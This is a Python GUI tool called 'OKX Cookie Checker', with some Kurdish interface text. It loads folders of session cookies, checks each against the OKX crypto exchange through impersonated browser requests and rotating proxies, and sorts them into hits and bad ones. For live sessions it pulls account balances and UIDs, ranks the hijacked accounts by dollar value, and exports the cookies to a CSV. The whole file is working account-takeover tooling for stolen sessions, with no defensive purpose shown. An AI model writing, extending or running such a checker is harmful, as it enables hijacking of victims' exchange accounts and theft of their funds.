"""
OKX Cookie Checker — GUI + Deep Check (balance / account)
pip install customtkinter curl_cffi
"""

import os
import random
import threading
import time
import queue as pyqueue
from collections import deque
from concurrent.futures import ThreadPoolExecutor

import customtkinter as ctk
from tkinter import filedialog, messagebox
from curl_cffi import requests as creq

BG      = "#0b0f14"
PANEL   = "#12181f"
CARD    = "#0f151b"
GREEN   = "#2ea043"
GREEN_H = "#3fb950"
RED     = "#da3633"
AMBER   = "#d29922"
GREY    = "#8b949e"
TXT     = "#e6edf3"

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")

BASE_HEADERS = {
    "User-Agent": UA,
    "Accept-Language": "en-US,en;q=0.9",
    "x-utc": "180",
    "devId": "",
    "Origin": "https://www.okx.com",
    "Referer": "https://www.okx.com/account/overview",
}


class Checker(ctk.CTk):
    def __init__(self):
        super().__init__()
        self.title("OKX Cookie Checker  •  v2.0 deep")
        self.geometry("1080x720")
        self.minsize(960, 640)
        self.configure(fg_color=BG)

        self.q = pyqueue.Queue()
        self.stop_event = threading.Event()
        self.running = False
        self.hits, self.bad, self.err = [], 0, 0
        self.total_usd = 0.0
        self.rows = []
        self.cpm_marks = deque()
        self.lock = threading.Lock()
        self.proxies = []

        self._build()
        self.after(80, self._drain)
        self.protocol("WM_DELETE_WINDOW", self._on_close)

    # ================= ڕووکار =================
    def _build(self):
        head = ctk.CTkFrame(self, fg_color="transparent")
        head.pack(fill="x", padx=18, pady=(14, 4))
        ctk.CTkLabel(head, text="OKX COOKIE CHECKER", font=("Consolas", 20, "bold"),
                     text_color=GREEN_H).pack(side="left")
        ctk.CTkLabel(head, text="  deep · balance · account",
                     font=("Consolas", 11), text_color=GREY).pack(side="left", pady=(6, 0))

        body = ctk.CTkFrame(self, fg_color=PANEL, corner_radius=10)
        body.pack(fill="x", padx=18, pady=4)

        self.cookie_dir = self._file_row(body, "Cookie Folder", self._pick_dir, first=True)
        self.proxy_file = self._file_row(body, "Proxy File (optional)", self._pick_proxy)

        trow = ctk.CTkFrame(body, fg_color="transparent")
        trow.pack(fill="x", padx=14, pady=(8, 2))
        ctk.CTkLabel(trow, text="Threads", width=110, anchor="w",
                     text_color=GREY, font=("Consolas", 12)).pack(side="left")
        self.threads = ctk.CTkSlider(trow, from_=1, to=25, number_of_steps=24,
                                     progress_color=GREEN, button_color=GREEN,
                                     button_hover_color=GREEN_H, command=self._thread_lbl)
        self.threads.set(4)
        self.threads.pack(side="left", fill="x", expand=True, padx=8)
        self.thread_lbl = ctk.CTkLabel(trow, text="4", width=34,
                                       font=("Consolas", 12, "bold"), text_color=TXT)
        self.thread_lbl.pack(side="left")

        self.deep_var = ctk.BooleanVar(value=True)
        ctk.CTkSwitch(body, text="Deep check (balance + account)", variable=self.deep_var,
                      progress_color=GREEN, font=("Consolas", 11),
                      text_color=GREY).pack(anchor="w", padx=18, pady=(2, 10))

        stats = ctk.CTkFrame(self, fg_color="transparent")
        stats.pack(fill="x", padx=18, pady=4)
        self.lbl_hit = self._stat(stats, "HIT", GREEN_H, 0)
        self.lbl_bad = self._stat(stats, "BAD", RED, 1)
        self.lbl_err = self._stat(stats, "ERROR", AMBER, 2)
        self.lbl_cpm = self._stat(stats, "CPM", GREY, 3)
        self.lbl_usd = self._stat(stats, "TOTAL $", GREEN_H, 4)

        brow = ctk.CTkFrame(self, fg_color="transparent")
        brow.pack(fill="x", padx=18, pady=(2, 8))
        self.btn_start = ctk.CTkButton(brow, text="▶  START", height=36, width=160,
                                       fg_color=GREEN, hover_color=GREEN_H,
                                       font=("Consolas", 13, "bold"), command=self.start)
        self.btn_start.pack(side="left")
        self.btn_stop = ctk.CTkButton(brow, text="■  STOP", height=36, width=110,
                                      fg_color="#21262d", hover_color=RED,
                                      font=("Consolas", 13, "bold"),
                                      state="disabled", command=self.stop)
        self.btn_stop.pack(side="left", padx=8)
        ctk.CTkButton(brow, text="Save CSV", height=36, width=110, fg_color="#21262d",
                      hover_color="#30363d", font=("Consolas", 12),
                      command=self.save_hits).pack(side="left")
        ctk.CTkButton(brow, text="Sort by $", height=36, width=110, fg_color="#21262d",
                      hover_color="#30363d", font=("Consolas", 12),
                      command=self.sort_rows).pack(side="left", padx=8)

        split = ctk.CTkFrame(self, fg_color="transparent")
        split.pack(fill="both", expand=True, padx=18, pady=(0, 8))
        split.grid_columnconfigure(0, weight=2)
        split.grid_columnconfigure(1, weight=3)
        split.grid_rowconfigure(1, weight=1)

        ctk.CTkLabel(split, text="LOG", font=("Consolas", 11, "bold"),
                     text_color=GREY, anchor="w").grid(row=0, column=0, sticky="w")
        ctk.CTkLabel(split, text="HITS  (2× click = copy cookie)", font=("Consolas", 11, "bold"),
                     text_color=GREY, anchor="w").grid(row=0, column=1, sticky="w", padx=(10, 0))

        self.log = ctk.CTkTextbox(split, fg_color=CARD, text_color=TXT,
                                  font=("Consolas", 11), corner_radius=8, wrap="word")
        self.log.grid(row=1, column=0, sticky="nsew", pady=(4, 0))
        self.log._textbox.tag_config("hit", foreground=GREEN_H)
        self.log._textbox.tag_config("bad", foreground=RED)
        self.log._textbox.tag_config("err", foreground=AMBER)
        self.log._textbox.tag_config("sys", foreground=GREY)
        self.log.configure(state="disabled")

        self.table = ctk.CTkScrollableFrame(split, fg_color=CARD, corner_radius=8)
        self.table.grid(row=1, column=1, sticky="nsew", padx=(10, 0), pady=(4, 0))
        for col, w in enumerate((28, 92, 118, 44, 56)):
            self.table.grid_columnconfigure(col, minsize=w, weight=0)
        self.table.grid_columnconfigure(5, weight=1)

        self.status = ctk.CTkLabel(self, text="Ready", font=("Consolas", 10),
                                   text_color=GREY, anchor="w")
        self.status.pack(fill="x", padx=20, pady=(0, 6))

    def _file_row(self, parent, label, browse, first=False):
        row = ctk.CTkFrame(parent, fg_color="transparent")
        row.pack(fill="x", padx=14, pady=(12 if first else 6, 0))
        ctk.CTkLabel(row, text=label, width=110, anchor="w",
                     text_color=GREY, font=("Consolas", 12)).pack(side="left")
        ent = ctk.CTkEntry(row, height=30, fg_color=CARD, border_color="#21262d",
                           font=("Consolas", 11), placeholder_text="—")
        ent.pack(side="left", fill="x", expand=True, padx=8)
        ctk.CTkButton(row, text="Browse", width=80, height=30, fg_color="#21262d",
                      hover_color="#30363d", font=("Consolas", 11),
                      command=browse).pack(side="left")
        return ent

    def _stat(self, parent, name, color, col):
        card = ctk.CTkFrame(parent, fg_color=CARD, corner_radius=8)
        card.grid(row=0, column=col, sticky="ew", padx=(0 if col == 0 else 8, 0))
        parent.grid_columnconfigure(col, weight=1)
        lbl = ctk.CTkLabel(card, text="0", font=("Consolas", 20, "bold"), text_color=color)
        lbl.pack(pady=(6, 0))
        ctk.CTkLabel(card, text=name, font=("Consolas", 10), text_color=GREY).pack(pady=(0, 6))
        return lbl

    def _thread_lbl(self, v):
        self.thread_lbl.configure(text=str(int(v)))

    def _pick_dir(self):
        d = filedialog.askdirectory(title="Cookie folder")
        if d:
            self.cookie_dir.delete(0, "end")
            self.cookie_dir.insert(0, d)

    def _pick_proxy(self):
        f = filedialog.askopenfilename(title="proxies.txt", filetypes=[("Text", "*.txt")])
        if f:
            self.proxy_file.delete(0, "end")
            self.proxy_file.insert(0, f)

    # ================= داواکاری =================
    def _get(self, path, cookie, px):
        return creq.get("https://www.okx.com" + path,
                        headers={**BASE_HEADERS, "Cookie": cookie,
                                 "Accept": "application/json"},
                        impersonate="chrome124", timeout=25,
                        allow_redirects=False, proxies=px)

    def _deep(self, cookie, px):
        info = {"usd": 0.0, "uid": "-", "lvl": "-", "coins": 0}
        try:
            b = self._get("/v5/account/balance", cookie, px)
            if b.status_code == 200:
                data = (b.json().get("data") or [{}])[0]
                info["usd"] = float(data.get("totalEq") or 0)
                info["coins"] = sum(1 for c in data.get("details", [])
                                    if float(c.get("eqUsd") or 0) >= 0.01)
        except Exception:
            pass
        try:
            c = self._get("/v5/account/config", cookie, px)
            if c.status_code == 200:
                d = (c.json().get("data") or [{}])[0]
                info["uid"] = d.get("uid", "-")
                info["lvl"] = d.get("acctLv", "-")
        except Exception:
            pass
        return info

    def _check(self, path):
        cookie = open(path, encoding="utf-8", errors="ignore").read().strip()
        if not cookie:
            return "ERR", cookie, None
        proxy = random.choice(self.proxies) if self.proxies else None
        px = {"http": proxy, "https": proxy} if proxy else None
        try:
            r = creq.get("https://www.okx.com/account/overview",
                         headers={**BASE_HEADERS, "Cookie": cookie},
                         impersonate="chrome124", timeout=25,
                         allow_redirects=False, proxies=px)

            if r.status_code in (301, 302, 307, 308):
                return ("BAD" if "/login" in r.headers.get("location", "") else "ERR"), cookie, None
            if r.status_code in (403, 429):
                return "ERR", cookie, None
            if r.status_code != 200:
                return "BAD", cookie, None

            j = self._get(f"/v5/account/balance?t={random.randint(10**12, 10**13)}", cookie, px)
            body = j.text.replace(" ", "").replace("\n", "")
            if j.status_code != 200 or '"code":"0"' not in body:
                return "BAD", cookie, None

            info = self._deep(cookie, px) if self.deep_var.get() else {"usd": 0.0, "uid": "-",
                                                                      "lvl": "-", "coins": 0}
            return "HIT", cookie, info
        except Exception:
            return "ERR", cookie, None

    def _worker(self, path):
        if self.stop_event.is_set():
            return
        res, cookie, info = self._check(path)
        with self.lock:
            self.cpm_marks.append(time.time())
        self.q.put(("result", res, path, cookie, info))

    def _runner(self, files, threads):
        with ThreadPoolExecutor(max_workers=threads) as ex:
            list(ex.map(self._worker, files))
        self.q.put(("done", None, None, None, None))

    # ================= کۆنترۆل =================
    def start(self):
        folder = self.cookie_dir.get().strip()
        if not os.path.isdir(folder):
            messagebox.showerror("هەڵە", "فۆڵدەرێکی ڕاست بنووسە.")
            return
        files = [os.path.join(folder, f) for f in os.listdir(folder)
                 if f.lower().endswith(".txt")]
        if not files:
            messagebox.showerror("هەڵە", "هیچ فایلی .txt نییە.")
            return

        self.proxies = []
        pf = self.proxy_file.get().strip()
        if pf and os.path.isfile(pf):
            self.proxies = [l.strip() for l in open(pf) if l.strip()]

        self.hits, self.bad, self.err, self.total_usd = [], 0, 0, 0.0
        for r in self.rows:
            r["frame"].destroy()
        self.rows.clear()
        self.cpm_marks.clear()
        self._set_stats()
        self.stop_event.clear()
        self.running = True
        self.btn_start.configure(state="disabled")
        self.btn_stop.configure(state="normal")
        self._log(f"› {len(files)} کۆکی | {int(self.threads.get())} هێڵ | "
                  f"{len(self.proxies)} پرۆکسی", "sys")
        self.status.configure(text="Running…")
        threading.Thread(target=self._runner,
                         args=(files, int(self.threads.get())), daemon=True).start()

    def stop(self):
        self.stop_event.set()
        self.status.configure(text="Stopping…")

    def save_hits(self):
        if not self.rows:
            messagebox.showinfo("بەتاڵ", "هیچ HIT ـێک نییە.")
            return
        with open("hits.csv", "w", encoding="utf-8") as f:
            f.write("file,usd,uid,acctLv,coins,cookie\n")
            for r in self.rows:
                f.write(f'"{r["file"]}",{r["usd"]},{r["uid"]},{r["lvl"]},'
                        f'{r["coins"]},"{r["cookie"]}"\n')
        self._log(f"› {len(self.rows)} HIT لە hits.csv پاشەکەوت کرا", "sys")

    # ================= خشتە =================
    def _add_row(self, d):
        f = ctk.CTkFrame(self.table, fg_color="#0a1015" if len(self.rows) % 2 else CARD,
                         corner_radius=4)
        f.grid(row=len(self.rows), column=0, columnspan=6, sticky="ew", pady=1)
        f.grid_columnconfigure(5, weight=1)
        usd = d["usd"]
        color = GREEN_H if usd >= 100 else (AMBER if usd > 0 else GREY)
        cells = [
            (str(len(self.rows) + 1), GREY, 28),
            (f"{usd:,.2f}$", color, 92),
            (d["uid"], TXT, 118),
            (d["lvl"], TXT, 44),
            (str(d["coins"]), GREY, 56),
            (os.path.basename(d["file"]), GREY, 0),
        ]
        for col, (txt, cl, w) in enumerate(cells):
            ctk.CTkLabel(f, text=txt, text_color=cl, font=("Consolas", 11),
                         anchor="w", width=w).grid(row=0, column=col, sticky="w", padx=3, pady=2)
        for w in (f,):
            w.bind("<Double-Button-1>", lambda e, c=d["cookie"]: self._copy(c))
            w.bind("<Button-1>", lambda e, u=d["uid"]: self.status.configure(
                text=f"UID {u} — دوو جار کلیک بکە بۆ کۆپیکردنی کۆکی"))
        d["frame"] = f
        self.rows.append(d)

    def _copy(self, cookie):
        self.clipboard_clear()
        self.clipboard_append(cookie)
        self.status.configure(text="کۆکی کۆپی کرا ✓")

    def sort_rows(self):
        self.rows.sort(key=lambda r: r["usd"], reverse=True)
        for i, r in enumerate(self.rows):
            r["frame"].grid_configure(row=i)

    # ================= نوێکردنەوە =================
    def _log(self, text, tag="sys"):
        self.log.configure(state="normal")
        self.log.insert("end", text + "\n", tag)
        self.log.see("end")
        self.log.configure(state="disabled")

    def _set_stats(self):
        self.lbl_hit.configure(text=str(len(self.rows)))
        self.lbl_bad.configure(text=str(self.bad))
        self.lbl_err.configure(text=str(self.err))
        self.lbl_usd.configure(text=f"{self.total_usd:,.0f}")

    def _drain(self):
        try:
            while True:
                kind, res, path, cookie, info = self.q.get_nowait()
                if kind == "done":
                    self.running = False
                    self.btn_start.configure(state="normal")
                    self.btn_stop.configure(state="disabled")
                    self.status.configure(text="Finished")
                    self._log("› تەواو بوو", "sys")
                elif res == "HIT":
                    info = info or {"usd": 0.0, "uid": "-", "lvl": "-", "coins": 0}
                    info["file"], info["cookie"] = path, cookie
                    self.total_usd += info["usd"]
                    self._add_row(info)
                    self._log(f"[HIT] {os.path.basename(path)} — {info['usd']:,.2f}$", "hit")
                    self._set_stats()
                elif res == "BAD":
                    self.bad += 1
                    self._log(f"[BAD] {os.path.basename(path)}", "bad")
                    self._set_stats()
                else:
                    self.err += 1
                    self._log(f"[ERR] {os.path.basename(path)}", "err")
                    self._set_stats()
        except pyqueue.Empty:
            pass

        now = time.time()
        while self.cpm_marks and now - self.cpm_marks[0] > 60:
            self.cpm_marks.popleft()
        self.lbl_cpm.configure(text=str(len(self.cpm_marks)))
        self.after(80, self._drain)

    def _on_close(self):
        self.stop_event.set()
        self.destroy()


if __name__ == "__main__":
    ctk.set_appearance_mode("dark")
    Checker().mainloop()